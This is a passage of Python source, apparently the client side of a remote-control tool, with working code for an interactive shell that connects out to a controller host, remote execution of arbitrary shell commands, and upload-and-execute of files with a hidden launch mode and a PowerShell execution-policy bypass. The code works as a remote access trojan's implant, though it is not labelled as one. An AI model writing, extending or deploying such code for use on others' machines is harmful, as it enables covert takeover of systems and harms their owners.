            pass
        finally:
            stop.set()
            try:
                sock.shutdown(socket.SHUT_WR)
            except OSError:
                pass

    threading.Thread(target=pump, name='pipe-shell-output', daemon=True).start()

    helper = _WindowsCtrlCHelper(proc.pid)

    input_queue = queue.Queue(maxsize=64)
    dropped = [0]
    stdin_lock = threading.Lock()

    def input_writer():
        while not stop.is_set():
            try:
                command = input_queue.get(timeout=0.2)
            except queue.Empty:
                continue
            if command is None:
                return
            try:
                payload = (command + '\r\n').encode('utf-8', 'replace')
                with stdin_lock:
                    proc.stdin.write(payload)
                    proc.stdin.flush()
            except (OSError, ValueError):
                stop.set()
                return

    writer_thread = threading.Thread(target=input_writer, name='pipe-shell-input',
                                     daemon=True)
    writer_thread.start()

    def echo(text):
        try:
            send_raw(text.encode('utf-8', 'replace'))
        except OSError:
            stop.set()

    decoder = codecs.getincrementaldecoder('utf-8')('replace')
    pending_escape = ''
    line = []
    last_was_cr = False
    try:
        while not stop.is_set():
            try:
                data = sock.recv(65536)
            except (OSError, BrokenPipeError):
                break
            if not data:
                break
            text, pending_escape = _filter_shell_keys(
                pending_escape + decoder.decode(data))
            for char in text:
                if char == '\n' and last_was_cr:
                    last_was_cr = False
                    continue
                last_was_cr = char == '\r'
                if char in ('\r', '\n'):
                    command = ''.join(line)
                    line = []
                    echo('\r\n')
                    try:
                        input_queue.put_nowait(command)
                    except queue.Full:
                        dropped[0] += 1
                        echo('\r\n[client] input queue full; line dropped\r\n')
                    continue
                if char in ('\x7f', '\x08'):
                    if line:
                        line.pop()
                        echo('\b \b')
                    continue
                if char == '\x03':
                    line = []
                    echo('^C\r\n')
                    if not helper.send():
                        # No real console event: deliver a literal ETX too;
                        # some PowerShell hosts still see it as an interrupt.
                        try:
                            with stdin_lock:
                                proc.stdin.write(b'\x03')
                                proc.stdin.flush()
                        except (OSError, ValueError):
                            stop.set()
                    continue
                if char == '\t':
                    # Completion needs a real console; treat Tab as spaces so
                    # the command is still readable and executable.
                    line.extend('    ')
                    echo('    ')
                    continue
                if char < ' ':
                    continue
                line.append(char)
                echo(char)
    except (OSError, BrokenPipeError):
        pass
    finally:
        stop.set()
        try:
            helper.close()
        except Exception:
            pass
        try:
            if proc.poll() is None:
                _kill_windows_process_tree(proc.pid)
        except Exception:
            pass
        try:
            proc.kill()
        except Exception:
            pass
        try:
            proc.stdin.close()
        except (OSError, ValueError):
            pass
        try:
            input_queue.put_nowait(None)
        except queue.Full:
            pass
        try:
            writer_thread.join(0.5)
        except Exception:
            pass
        try:
            proc.wait(timeout=0.5)
        except Exception:
            pass

def _interactive_shell_thread(host, port, scheme='auto', token=None,
                              state=None):
    """Background worker: run one interactive shell session for the controller."""
    state = _state_or_default(state)
    sock = None
    try:
        if state.shell_cancel.is_set():
            return
        try:
            sock = _connect_shell(host, port, scheme, token, state=state)
        except OSError as e:
            if not state.shell_cancel.is_set():
                print('[!] shell: could not reach the controller shell channel: {}'.format(e))
            return
        with state.shell_lock:
            if state.shell_cancel.is_set():
                return
            state.shell_sock[0] = sock

        try:                            # terminal-size handshake (rows, cols)
            sock.settimeout(SHELL_HANDSHAKE_TIMEOUT)
            rows, cols = struct.unpack('!HH', _recv_exact(sock, 4))
            sock.settimeout(None)
        except Exception as e:
            if not state.shell_cancel.is_set():
                print('[!] shell: handshake failed: {}'.format(e))
            return
        if state.shell_cancel.is_set():
            return
        if rows <= 0 or cols <= 0:
            rows, cols = 24, 80

        print('[+] Interactive shell session started ({}x{}).'.format(rows, cols))
        if os.name == 'nt':
            _shell_windows(sock, rows, cols)
        else:
            _shell_unix(sock, rows, cols)
        print('[+] Interactive shell session ended.')
    except Exception as e:
        print('[!] shell session error: {}'.format(e))
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
        with state.shell_lock:
            if state.shell_sock[0] is sock:
                state.shell_sock[0] = None
            if state.shell_thread[0] is threading.current_thread():
                state.shell_thread[0] = None
        state.shell_busy.release()


def start_interactive_shell(control_socket, host, port, scheme='auto',
                            token=None, req_id=None):
    """Handle a 'shell' request from the controller: one interactive shell,
    in the background, so the main command connection keeps working."""
    state = getattr(control_socket, 'state', None) or _DEFAULT_STATE
    if not state.shell_busy.acquire(blocking=False):
        send_msg(control_socket, {'type': 'error', 'id': req_id,
                                  'data': 'an interactive shell is already running'})
        return
    try:
        with state.shell_lock:
            # A new shell request is a fresh session; clear a cancel left by
            # the previous control link before the worker can see it.
            state.shell_cancel.clear()
            thread = threading.Thread(
                target=_interactive_shell_thread,
                args=(host, port, scheme, token, state),
                name='interactive-shell', daemon=True)
            state.shell_thread[0] = thread
        thread.start()
    except Exception as e:
        with state.shell_lock:
            state.shell_thread[0] = None
        state.shell_busy.release()
        send_msg(control_socket, {'type': 'error', 'id': req_id, 'data': 'shell: {}'.format(e)})


# ---------------------------------------------------------------------------
# Command control ("cancel"): commands run in their own process group so
# the controller can stop a long one (Ctrl+Z there) and keep the client alive.
# ---------------------------------------------------------------------------

def _signal_session(session_id, sig):
    """Signal every process in one session (best effort, POSIX only).

    A non-interactive `/bin/sh` keeps background children in the shell's
    process group, but a job-control shell (fish/bash -i) gives each job its
    own process group while all remain in the shell's session.  killpg() alone
    misses those jobs once the shell exits and they are reparented away.
    Explicitly daemonized jobs (setsid) leave the session and are left alone.
    """
    if os.name == 'nt':
        return
    signaled = False
    if os.path.isdir('/proc'):
        try:
            entries = os.listdir('/proc')
        except OSError:
            entries = []
        for entry in entries:
            if not entry.isdigit():
                continue
            try:
                with open('/proc/{}/stat'.format(entry)) as f:
                    data = f.read()
                fields = data[data.rfind(')') + 2:].split()
                if len(fields) < 4 or int(fields[3]) != session_id:
                    continue
                os.kill(int(entry), sig)
                signaled = True
            except (OSError, ValueError, IndexError):
                continue
        return signaled
    # macOS/BSD have no /proc; ps can tell us the session id.
    try:
        result = subprocess.run(['ps', '-axo', 'pid=,sess='],
                                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                                timeout=5)
        for line in result.stdout.decode('ascii', 'replace').splitlines():
            parts = line.split()
            if len(parts) >= 2 and parts[1].isdigit() \
                    and int(parts[1]) == session_id:
                try:
                    os.kill(int(parts[0]), sig)
                    signaled = True
                except (OSError, ValueError):
                    pass
    except Exception:
        pass
    return signaled


def _kill_orphan_group(pid):
    """Stop children left in a command shell's process group/session.

    Called when the direct shell has already exited (for example a cancel
    arrives during the short tail-collection window).  The shell pid is both
    the process-group id (start_new_session) and the session id created by
    pty.fork for the interactive shell.
    """
    if os.name == 'nt':
        return
    for sig, pause in ((signal.SIGTERM, 0.05), (signal.SIGKILL, 0.0)):
        try:
            os.killpg(pid, sig)
        except OSError:
            pass
        _signal_session(pid, sig)
        if pause:
            time.sleep(pause)


def _kill_process(proc):
    """Stop a running command, children included."""
    if proc.poll() is not None:
        # The shell is gone, but `cmd &` children can still be alive and hold
        # the output pipe. A cancel in that window must clean them up too.
        _kill_orphan_group(proc.pid)
        return
    if os.name == 'nt':
        try:
            result = subprocess.run(['taskkill', '/F', '/T', '/PID', str(proc.pid)],
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                    timeout=3, creationflags=CREATE_NO_WINDOW)
            if result.returncode == 0:
                return              # taskkill really stopped the tree
        except Exception:
            pass
        # taskkill can fail (access denied, a process that already changed
        # state, ...): kill the direct child as the fallback instead of
        # pretending the command is gone.
        try:
            proc.kill()
        except Exception:
            pass
        return

    try:
        group = os.getpgid(proc.pid)
    except OSError:
        group = None
    for sig, grace in ((signal.SIGTERM, 1.0), (signal.SIGKILL, 2.0)):
        try:
            if group is not None:
                os.killpg(group, sig)
            else:
                proc.send_signal(sig)
        except OSError:
            return
        try:
            proc.wait(timeout=grace)
            return
        except subprocess.TimeoutExpired:
            continue


def _cleanup_leftover_group(pid):
    """Hang up background jobs when their command shell has exited.

    `cmd &` is not a supported way to keep a job running here: Ctrl+B on the
    controller is (it keeps the whole operation tracked). A job left behind
    would be an untracked orphan holding the command pipe, so give the shell's
    process group a SIGHUP. Explicitly daemonized jobs (setsid/nohup) escape
    this and keep running, as they would in a real terminal."""
    if os.name == 'nt':
        return
    try:
        os.killpg(pid, signal.SIGHUP)
    except OSError:
        pass


def _decode_command_output(data):
    """Decode command output; Windows console tools use the OEM code page."""
    if not data:
        return ''
    if os.name == 'nt':
        try:
            import ctypes
            oem = 'cp{}'.format(ctypes.windll.kernel32.GetOEMCP())
            try:
                return data.decode('utf-8')
            except UnicodeDecodeError:
                return data.decode(oem, errors='replace')
        except Exception:
            pass
    return data.decode('utf-8', errors='replace')


def run_command(conn, command, current_dir, req_id=None, job=None):
    """Run one shell command and return (output_text, stop, exit_code).

    The command gets its own session/process group, so the whole tree can be
    killed when the controller cancels this request (Ctrl+Z / 'stop') or when
    the control connection dies.  exit_code is the real process status for a
    normally finished command; it is None when the command was stopped.

    The control socket is *not* read here any more.  `job` carries an Event
    that the receive loop sets to cancel this command, so this function never
    competes with the single receive loop for messages: that is what lets
    several long commands run at once after the controller presses Ctrl+B."""
    own_job = job is None
    if own_job:
        job = _new_job(req_id)
        _register_job(job, state=getattr(conn, 'state', None))
    if os.name == 'nt':
        kwargs = {'creationflags': (subprocess.CREATE_NEW_PROCESS_GROUP
                                    | CREATE_NO_WINDOW)}
    else:
        kwargs = {'start_new_session': True}
        shell_exe = _shell_executable()
        if shell_exe:
            kwargs['executable'] = shell_exe
    try:
        proc = subprocess.Popen(command, shell=True, cwd=current_dir,
                                stdin=subprocess.DEVNULL,
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                **kwargs)
    except Exception as e:
        if own_job:
            _unregister_job(job)
        return '{}'.format(e), False, 127

    chunks = []
    size = [0]
    last_data = [time.time()]
    reader_done = threading.Event()
    stop_reader = threading.Event()

    def reader():
        # Windows select() only understands sockets. PeekNamedPipe lets us
        # poll a pipe without blocking forever; a background child holding
        # the pipe open used to pin this thread and its handle after the
        # command had already returned.
        win_handle = win_kernel32 = win_avail = None
        ctypes_mod = None
        if os.name == 'nt':
            try:
                import ctypes
                import msvcrt
                ctypes_mod = ctypes
                win_kernel32 = ctypes.windll.kernel32
                win_handle = msvcrt.get_osfhandle(proc.stdout.fileno())
                win_avail = ctypes.c_ulong()
            except Exception:
                win_handle = None
        try:
            while not stop_reader.is_set():
                amount = 65536
                if os.name == 'nt':
                    if win_handle is None:
                        break
                    if not win_kernel32.PeekNamedPipe(
                            win_handle, None, 0, None,
                            ctypes_mod.byref(win_avail), None):
                        break
                    if win_avail.value == 0:
                        time.sleep(0.05)
                        continue
                    amount = min(amount, int(win_avail.value))
                else:
                    # Bounded select: a background job can keep the pipe open
                    # long after the shell exits, and a plain blocking read
                    # would pin this daemon thread (and its FD) forever.
                    ready, _, _ = select.select([proc.stdout], [], [], 0.05)
                    if not ready:
                        continue
                data = os.read(proc.stdout.fileno(), amount)
                if not data:
                    break
                last_data[0] = time.time()
                if size[0] < MAX_OUTPUT:
                    chunks.append(data)
                    size[0] += len(data)
        except (OSError, ValueError):
            pass
        finally:
            reader_done.set()

    reader_thread = threading.Thread(target=reader, daemon=True)
    reader_thread.start()
    with job['lock']:
        job['proc'] = proc          # a cancel from the receive loop can kill it

    killed = truncated = stop = False
    kill_why = 'Ctrl+Z'
    shell_exited_at = None
    clean_exit = False
    exit_code = None
    while True:
        if job['cancel'].is_set():
            # Ctrl+Z / 'stop' on the controller (or a lost connection, which
            # cancels every job): stop this command's whole process tree.
            kill_why = job.get('why') or 'Ctrl+Z'
            job['killed'] = True
            _kill_process(proc)
            killed = True
            break
        if size[0] >= MAX_OUTPUT and not truncated:
            # The command writes faster than any link could carry: stop
            # collecting output (the reader thread keeps draining the pipe, so
            # the command never blocks on it). The command itself keeps running
            # - Ctrl+Z / 'stop' on the controller is what ends it.
            truncated = True
        exited = proc.poll() is not None
        if exited:
            if shell_exited_at is None:
                shell_exited_at = time.time()
            if (reader_done.is_set()
                    or (time.time() - last_data[0]) > 0.5
                    or (time.time() - shell_exited_at) > 2.0):
                # The shell is gone. A background child may still hold stdout
                # open and even write forever; 2 s is enough to collect its
                # tail, then the reader is stopped so nothing leaks.
                clean_exit = True
                try:
                    exit_code = proc.returncode
                except Exception:
                    exit_code = None
                break
        # This worker never reads the control socket: the single receive loop
        # in main() owns it and routes frames, cancels, transfers and new
        # requests.  Wait for output/EOF (which makes short commands return
        # immediately) or for our own cancel event.  Because the wait is
        # short, a Ctrl+Z kills the process within a tick.
        if os.name == 'nt' or reader_done.is_set():
            job['cancel'].wait(0.05)
        else:
            readable, _, _ = select.select([proc.stdout], [], [], 0.05)
            if proc.stdout in readable:
                time.sleep(0.001)   # output flowing: let the reader drain it

    with job['lock']:
        job['proc'] = None
    if clean_exit and not (killed or stop):
        _cleanup_leftover_group(proc.pid)
    stop_reader.set()
    reader_thread.join(timeout=1.5)
    # Close the pipe even if the reader is still winding down: on Windows a
    # blocked ReadFile/handle would otherwise outlive the command and leak one
    # thread plus one handle per backgrounded command.
    if os.name == 'nt' or not reader_thread.is_alive():
        try:
            proc.stdout.close()
        except OSError:
            pass
    text = _decode_command_output(b''.join(chunks))
    notes = []
    if killed:
        notes.append('[client] command stopped by the controller ({})'.format(kill_why))
    if truncated:
        notes.append('[client] output cut off after {} MB (the command kept running)'.format(
            '{:g}'.format(round(MAX_OUTPUT / (1024.0 * 1024.0), 2))))
    if notes:
        if text and not text.endswith('\n'):
            text += '\n'
        text += '\n'.join(notes)
    if killed or stop:
        exit_code = None
    if own_job:
        _unregister_job(job)
    return text, stop, exit_code


# ---------------------------------------------------------------------------
# upex (upload & execute): the controller uploads the file(s), then sends one
# 'upex' request naming the files already in this directory.  Compilation,
# interpreter selection, fallback order and hidden mode stay on the client so
# every target OS uses its own native commands without shell-quoting guesses
# made on the controller.
# ---------------------------------------------------------------------------

_UPEX_APP_TYPES = {
    'py', 'c', 'cpp', 'cs', 'js', 'ts', 'swift', 'sh', 'bat',
    'ps1', 'vbs', 'exe', 'elf', 'macho', 'bin',
}
_UPEX_AUTO_TYPES = {'py', 'cs', 'js', 'sh'}
_UPEX_EXTENSIONS = {
    '.py': 'py', '.pyw': 'py',
    '.c': 'c',
    '.cc': 'cpp', '.cpp': 'cpp', '.cxx': 'cpp', '.c++': 'cpp',
    '.cs': 'cs',
    '.js': 'js', '.mjs': 'js', '.cjs': 'js',
    '.ts': 'ts',
    '.swift': 'swift',
    '.sh': 'sh', '.bash': 'sh',
    '.bat': 'bat', '.cmd': 'bat',
    '.ps1': 'ps1',
    '.vbs': 'vbs',
    '.exe': 'exe',
    '.elf': 'elf',
    '.macho': 'macho',
}


def _upex_simple_name(value):
    """Return a safe single filename for the client's current directory."""
    if not isinstance(value, str):
        return None
    name = value.replace('\\', '/')
    if (not name or name in ('.', '..') or '\x00' in name
            or '/' in name or name.startswith('/')):
        return None
    return name


def _upex_type_from_name(name):
    return _UPEX_EXTENSIONS.get(os.path.splitext(name)[1].lower(), '')


def _upex_detect_type(path, hint=''):
    """Detect an app type, including extensionless ELF/Mach-O/shell files."""
    hint = (hint or '').lower()
    if hint in _UPEX_APP_TYPES:
        return hint
    by_name = _upex_type_from_name(os.path.basename(path))
    if by_name:
        return by_name
    try:
        with open(path, 'rb') as f:
            head = f.read(160)
    except OSError:
        return 'unknown'
    if head.startswith(b'\x7fELF'):
        return 'elf'
    if head[:4] in (b'\xfe\xed\xfa\xce', b'\xce\xfa\xed\xfe',
                    b'\xfe\xed\xfa\xcf', b'\xcf\xfa\xed\xfe',
                    b'\xca\xfe\xba\xbe', b'\xbe\xba\xfe\xca'):
        return 'macho'
    if head.startswith(b'MZ'):
        return 'exe'
    if head.startswith(b'#!'):
        first = head.split(b'\n', 1)[0].lower()
        if b'python' in first:
            return 'py'
        if b'node' in first:
            return 'js'
        if b'sh' in first:
            return 'sh'
    # A bare executable is the documented extensionless shell/ELF/Mach-O case
    # on Unix.  Windows needs an explicit .exe (or a file association).
    return 'bin' if os.name != 'nt' else 'unknown'


def _upex_attempt(label, command, run=''):
    """One command to try; run is an optional second command after success."""
    return {'label': label, 'command': command, 'run': run}


def _upex_auto_command(auto, app, auto_type, hidden):
    """Return (attempts, error) for the selected auto launcher.

    New-Feature-Add.txt specifies the exact command names.  Do not probe PATH:
    execute the command and let its own failure drive the documented fallback.
    """
    auto_type = (auto_type or _upex_type_from_name(auto)).lower()
    if auto_type not in _UPEX_AUTO_TYPES:
        return [], 'auto mode supports only py, cs, js and sh'
    flag = ' --hidden' if hidden else ''
    if auto_type == 'py':
        # Use the Windows Python launcher on Windows and the literal python
        # command from the auto.py section elsewhere.  No quotes are added.
        launcher = 'python.exe' if os.name == 'nt' else 'python'
        return [_upex_attempt(
            launcher, '{} {} {} {}'.format(launcher, auto, app, flag))], ''
    if auto_type == 'cs':
        # The '--' belongs to dotnet and is used only for the C# launcher.
        return [_upex_attempt(
            'dotnet', 'dotnet run --file {} -- {} {}'.format(
                auto, app, flag))], ''
    if auto_type == 'js':
        return [_upex_attempt(
            'node', 'node {} {} {}'.format(auto, app, flag))], ''
    # POSIX shell launcher: bash first, then sh, then the executable bit.
    # These are tried by execution failure, not by checking whether they exist.
    attempts = [
        _upex_attempt('bash', 'bash {} {} {}'.format(auto, app, flag)),
        _upex_attempt('sh', 'sh {} {} {}'.format(auto, app, flag)),
    ]
    if os.name != 'nt':
        attempts.append(_upex_attempt(
            'chmod', 'chmod +x {} && ./{} {} {}'.format(
                auto, auto, app, flag)))
    return attempts, ''


def _upex_compiler_candidates(app, app_type):
    """Compile attempts in the exact OS priority order from the spec.

    Availability is never probed.  A failed compiler command is what moves the
    plan to the next documented compiler.
    """
    windows = os.name == 'nt'
    mac = is_macos()
    android = is_android()
    ios = is_ios()
    base = os.path.splitext(os.path.basename(app))[0]
    output = base + ('.exe' if windows else '')
    run = '.\\' + output if windows else './' + output
    if app_type == 'c':
        if windows:
            return [
                _upex_attempt('cl', 'cl /Fe:{} {}'.format(output, app), run),
                _upex_attempt('gcc', 'gcc {} -o {}'.format(app, output), run)
            ]
        if android:
            # Termux normally provides clang, but keep the existing gcc-first
            # order and fall back only after a real failure.
            return [
                _upex_attempt('gcc', 'gcc {} -o {}'.format(app, output), run),
                _upex_attempt('clang', 'clang {} -o {}'.format(app, output), run)
            ]
        if mac or ios:
            return [
                _upex_attempt('clang', 'clang {} -o {}'.format(app, output), run),
                _upex_attempt('gcc', 'gcc {} -o {}'.format(app, output), run)
            ]
        return [
            _upex_attempt('gcc', 'gcc {} -o {}'.format(app, output), run)
        ]

    if app_type == 'cpp':
        if windows:
            return [
                _upex_attempt('cl', 'cl /EHsc /Fe:{} {}'.format(output, app), run),
                _upex_attempt('g++', 'g++ {} -o {}'.format(app, output), run)
            ]
        if android:
            return [
                _upex_attempt('g++', 'g++ {} -o {}'.format(app, output), run),
                _upex_attempt('clang++', 'clang++ {} -o {}'.format(app, output), run)
            ]
        if mac or ios:
            return [
                _upex_attempt('clang++', 'clang++ {} -o {}'.format(app, output), run)
            ]
        return [
            _upex_attempt('g++', 'g++ {} -o {}'.format(app, output), run)
        ]
    return []


def _upex_app_plan(app, app_type, hidden):
    """Build the exact OS command attempts for one app.

    No interpreter or compiler is looked up in PATH.  Commands are constructed
    from New-Feature-Add.txt and executed as written; only the documented
    alternatives are attempted after a real command failure.
    """
    app_type = (app_type or _upex_type_from_name(app)).lower()
    windows = os.name == 'nt'
    mac = is_macos()
    ios = is_ios()

    if hidden:
        return None, 'hidden mode is only available with an auto launcher'

    if app_type == 'py':
        launcher = 'python.exe' if windows else 'python3'
        return {'attempts': [
            _upex_attempt(launcher, '{} {}'.format(launcher, app))]}, ''
    if app_type == 'js':
        return {'attempts': [
            _upex_attempt('node', 'node {}'.format(app))]}, ''
    if app_type == 'cs':
        # dotnet first; csc is only reached if dotnet actually fails.
        output = os.path.splitext(os.path.basename(app))[0] + '.exe'
        run = '.\\' + output if windows else 'mono ' + output
        return {'attempts': [
            _upex_attempt('dotnet', 'dotnet run --file {}'.format(app)),
            _upex_attempt('csc', 'csc /out:{} {}'.format(output, app), run),
        ]}, ''
        
    if app_type in ('c', 'cpp'):
        attempts = _upex_compiler_candidates(app, app_type)
        if not attempts:
            return None, 'unsupported {} compiler'.format(app_type.upper())
        return {'attempts': attempts}, ''
    if app_type == 'swift':
        base = os.path.splitext(os.path.basename(app))[0]
        output = base + ('.exe' if windows else '')
        run = '.\\' + output if windows else './' + output
        return {'attempts': [
            _upex_attempt('swift', 'swift {}'.format(app)),
            _upex_attempt('swiftc', 'swiftc {} -o {}'.format(app, output), run),
        ]}, ''
    if app_type == 'sh':
        if windows:
            # Not part of the Windows matrix, but keep the existing support
            # without probing: bash, then sh, both executed literally.
            return {'attempts': [
                _upex_attempt('bash', 'bash {}'.format(app)),
                _upex_attempt('sh', 'sh {}'.format(app)),
            ]}, ''
        return {'attempts': [
            _upex_attempt('chmod', 'chmod +x {} && ./{}'.format(
                app, app))]}, ''
    if app_type == 'bat':
        if not windows:
            return None, '.bat files run on Windows only'
        return {'attempts': [
            _upex_attempt('cmd', '.\\' + app)]}, ''
    if app_type == 'ps1':
        if not windows:
            return None, '.ps1 files run on Windows only'
        # Set-ExecutionPolicy is scoped to this PowerShell process, so it
        # must run in the same invocation as the uploaded script.  Upex names
        # are single basenames without spaces; this matches the literal command
        # form in New-Feature-Add.txt and avoids cmd.exe quoting hazards.
        command = (f'powershell -ExecutionPolicy Bypass -File {app}')
        return {'attempts': [
            _upex_attempt('powershell', command)]}, ''
    if app_type == 'vbs':
        if not windows:
            return None, '.vbs files run on Windows only'
        return {'attempts': [
            _upex_attempt('cscript',  f'cscript.exe .\\{app}')]}, ''
    if app_type == 'exe':
        if not windows:
            return None, '.exe files run on Windows only'
        return {'attempts': [
            _upex_attempt('cmd', '.\\' + app)]}, ''
    if app_type == 'elf':
        if windows or mac or ios:
            return None, '.elf files run on Linux/Android only'
        return {'attempts': [
            _upex_attempt('chmod', 'chmod +x {} && ./{}'.format(
                app, app))]}, ''
    if app_type == 'macho':
        if not (mac or ios):
            return None, '.macho files run on macOS/iOS only'
        return {'attempts': [
            _upex_attempt('chmod', 'chmod +x {} && ./{}'.format(
                app, app))]}, ''
    if app_type == 'bin':
        if windows:
            return None, ('an extensionless executable needs Linux/macOS; '
                          'use app.exe on Windows')
        return {'attempts': [
            _upex_attempt('chmod', 'chmod +x {} && ./{}'.format(
                app, app))]}, ''
    if app_type == 'ts':
        return None, ('TypeScript needs an auto launcher; use '
                      '"upex auto.py app.ts", auto.cs, auto.js or auto.sh')
    return None, 'unsupported app type'


def _upex_append(parts, text):
    text = (text or '').strip()
    if text:
        parts.append(text)


def _upex_execute_attempts(conn, req_id, current_dir, attempts, job=None):
    """Try commands in order; stop at the first success.

    A successful compile attempt with a ``run`` command immediately runs that
    binary and returns its status.  A failed command advances to the next
    documented alternative.  No PATH check happens before any command.
    """
    parts = []
    last_code = None
    for index, attempt in enumerate(attempts):
        text, stop, code = run_command(
            conn, attempt['command'], current_dir, req_id, job)
        _upex_append(parts, text)
        if stop or code is None:
            return '\n'.join(parts), stop, code
        last_code = code
        if code == 0:
            run = attempt.get('run')
            if not run:
                return '\n'.join(parts), False, 0
            text, stop, code = run_command(conn, run, current_dir, req_id, job)
            _upex_append(parts, text)
            return '\n'.join(parts), stop, code
        if index + 1 < len(attempts):
            parts.append('[upex] {} failed (exit {}); trying the next option'
                         .format(attempt['label'], code))
    if not parts:
        parts.append('[upex] no command could run the app')
    return '\n'.join(parts), False, last_code


def run_upex(conn, msg, current_dir, req_id=None, job=None):
    """Handle one 'upex' request after the controller uploaded the file(s)."""
    app = _upex_simple_name(msg.get('app'))
    if not app:
        return 'upex: unsafe or missing app filename', False, 1
    app_path = os.path.join(current_dir, app)
    if not os.path.isfile(app_path):
        return 'upex: file not found: {}'.format(app), False, 1
    app_type = _upex_detect_type(app_path, msg.get('app_type'))
    if app_type not in _UPEX_APP_TYPES:
        return 'upex: unsupported app type for {}'.format(app), False, 1

    auto = msg.get('auto')
    hidden = bool(msg.get('hidden'))
    if auto:
        auto = _upex_simple_name(auto)
        if not auto:
            return 'upex: unsafe or missing auto filename', False, 1
        auto_path = os.path.join(current_dir, auto)
        if not os.path.isfile(auto_path):
            return 'upex: auto file not found: {}'.format(auto), False, 1
        auto_type = (msg.get('auto_type') or
                     _upex_type_from_name(auto)).lower()
        attempts, error = _upex_auto_command(auto, app, auto_type, hidden)
        if error:
            return 'upex: {}'.format(error), False, 1
        text, stop, code = _upex_execute_attempts(
            conn, req_id, current_dir, attempts, job)
        if code not in (None, 0):
            note = '[upex] auto launcher exited with status {}'.format(code)
            text = '{}\n{}'.format(text, note) if text.strip() else note
        return text, stop, code

    if hidden:
        return 'upex: --hidden is only available with an auto launcher', False, 1
    plan, error = _upex_app_plan(app, app_type, hidden)
    if error:
        return 'upex: {}'.format(error), False, 1
    return _upex_execute_attempts(
        conn, req_id, current_dir, plan['attempts'], job)


# ---------------------------------------------------------------------------
# Python 3.9 compatibility shim for the embedded search engine.
# search.py is copied verbatim and declares its dataclasses with slots=True,
# which only exists on Python 3.10+.  client.py still supports 3.9, so on 3.9
# drop the slots optimisation instead of failing to import the whole client.
# Nothing else in client.py uses dataclass(slots=True).
# ---------------------------------------------------------------------------
if sys.version_info < (3, 10):            # pragma: no cover - 3.9 only
    import dataclasses as _dataclasses

    _dataclass_310 = _dataclasses.dataclass

    def _dataclass_39(*args, **kwargs):
        kwargs.pop('slots', None)          # slots= is a 3.10 keyword
        return _dataclass_310(*args, **kwargs)

    _dataclasses.dataclass = _dataclass_39


# ---------------------------------------------------------------------------
# Constants & Tunables
# ---------------------------------------------------------------------------

SMALL_FILE_THRESHOLD = 256 * 1024          # 256 KiB: single os.read() syscall
MMAP_FILE_THRESHOLD = 128 * 1024 * 1024    # 128 MiB: zero-copy mmap
STREAM_CHUNK_SIZE = 8 * 1024 * 1024        # 8 MiB: streaming chunk size
LOWER_CHUNK_SIZE = 4 * 1024 * 1024         # 4 MiB: L3-cache chunk size for -i mmap scan
MAX_LINE_CARRY = 16 * 1024 * 1024          # 16 MiB: cap carry-over on huge binary/minified lines
BINARY_PROBE_BYTES = 8192                  # Header bytes inspected for NUL heuristic
MAX_DISPLAY_LINE_CHARS = 300               # Snippet length cap for gigantic lines
MIN_MULTIPROC_FILES = 128                  # Above this count on fork OS, fan out across processes
MIN_MULTIPROC_BYTES = 8 * 1024 * 1024      # Or above 8 MiB total queued size
MIN_SPAWN_FILES = 300                      # Higher threshold on spawn OS (Windows/macOS)
MIN_SPAWN_BYTES = 24 * 1024 * 1024         # 24 MiB threshold on spawn OS
WORKER_BATCH_FILES = 64                    # Files per IPC batch
WORKER_BATCH_BYTES = 4 * 1024 * 1024       # Target bytes per IPC batch
FIND_FASTPATH_MAX_PATTERNS = 16            # C bytes.find threshold when patterns lack shared prefix

# Pseudo-filesystems / virtual directories skipped during `> system` / `> all`
# because reading device nodes or /proc/kcore / /sys hardware registers can hang
# indefinitely or read petabytes of virtual memory.
VIRTUAL_ROOT_DIRS = frozenset({"/proc", "/sys", "/dev"})
VIRTUAL_FS_TYPES = frozenset({
    "proc", "sysfs", "devtmpfs", "devpts", "devfs", "cgroup", "cgroup2",
    "pstore", "bpf", "tracefs", "debugfs", "configfs", "securityfs",
    "selinuxfs", "functionfs", "nsfs", "sockfs", "pipefs", "anon_inodefs",
    "efivarfs", "fusectl", "fuse.portal", "fuse.gvfsd-fuse",
    "hugetlbfs", "mqueue", "autofs", "rpc_pipefs", "binfmt_misc",
})
# Known dangerous/infinite virtual files even when --virtual or explicit /proc dir
DANGEROUS_VIRTUAL_PATHS = frozenset({
    "/proc/kcore", "/proc/kmsg", "/proc/kallsyms", "/proc/vmcore",
    "/proc/kpagecgroup", "/proc/kpagecount", "/proc/kpageflags",
})
DANGEROUS_PROC_SUFFIXES = (
    "/mem", "/pagemap", "/clear_refs", "/kpagecount", "/kpageflags",
)


# ---------------------------------------------------------------------------
# Terminal Colors & Sanitization
# ---------------------------------------------------------------------------

class Palette:
    def __init__(self, enabled: bool) -> None:
        if enabled:
            self.RESET = "\033[0m"
            self.BOLD = "\033[1m"
            self.DIM = "\033[2m"
            self.CYAN = "\033[36m"
            self.GREEN = "\033[32m"
            self.YELLOW = "\033[33m"
            self.MAGENTA = "\033[35m"
            self.RED = "\033[31m"
        else:
            self.RESET = ""
            self.BOLD = ""
            self.DIM = ""
            self.CYAN = ""
            self.GREEN = ""
            self.YELLOW = ""
            self.MAGENTA = ""
            self.RED = ""


_CTRL_TRANS = str.maketrans({
    c: f"\\x{c:02x}"
    for c in list(range(0x00, 0x20)) + [0x7F]
    if c != 0x09  # preserve tab
})


def sanitize_text(s: str) -> str:
    """Escape ASCII control characters so terminal output never corrupts."""
    return s.translate(_CTRL_TRANS)


def format_line_snippet(line_text: str, match_spans: list[tuple[int, int]] | None = None) -> str:
    """Clean and bound long lines around the first match for readable output."""
    cleaned = sanitize_text(line_text)
    if len(cleaned) <= MAX_DISPLAY_LINE_CHARS:
        return cleaned
    if match_spans:
        start_idx = max(0, match_spans[0][0] - 80)
    else:
        start_idx = 0
    end_idx = min(len(cleaned), start_idx + MAX_DISPLAY_LINE_CHARS)
    prefix = "..." if start_idx > 0 else ""
    suffix = "..." if end_idx < len(cleaned) else ""
    return f"{prefix}{cleaned[start_idx:end_idx]}{suffix}"


def extract_line_snippet(
    buf: bytes | bytearray | mmap.mmap,
    ls: int,
    le: int,
    rel_hit: int = 0,
    match_len: int = 0,
) -> str:
    """
    Extract and sanitize a bounded snippet from buf[ls:le] in O(1) memory/time
    even on multi-megabyte minified lines, aligned on UTF-8 boundaries.
    """
    if le > ls and buf[le - 1] == 13:  # strip trailing '\r'
        le -= 1
    line_len = le - ls
